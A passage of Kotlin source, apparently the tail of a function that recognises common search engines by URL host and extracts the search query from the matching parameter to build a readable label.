                host.contains("bing")       -> "Bing" to "q"
                host.contains("duckduckgo") -> "DuckDuckGo" to "q"
                host.contains("ecosia")     -> "Ecosia" to "q"
                host.contains("brave")      -> "Brave" to "q"
                host.contains("youtube")    -> "YouTube" to "search_query"
                host.contains("yahoo")      -> "Yahoo" to "p"
                host.contains("yandex")     -> "Yandex" to "text"
                host.contains("baidu")      -> "Baidu" to "wd"
                else -> return null
            }
            val query = uri.getQueryParameter(param)
            if (query.isNullOrBlank()) null else "$engine Search: '$query'"
        } catch (e: Exception) {
            null
        }
    }
}
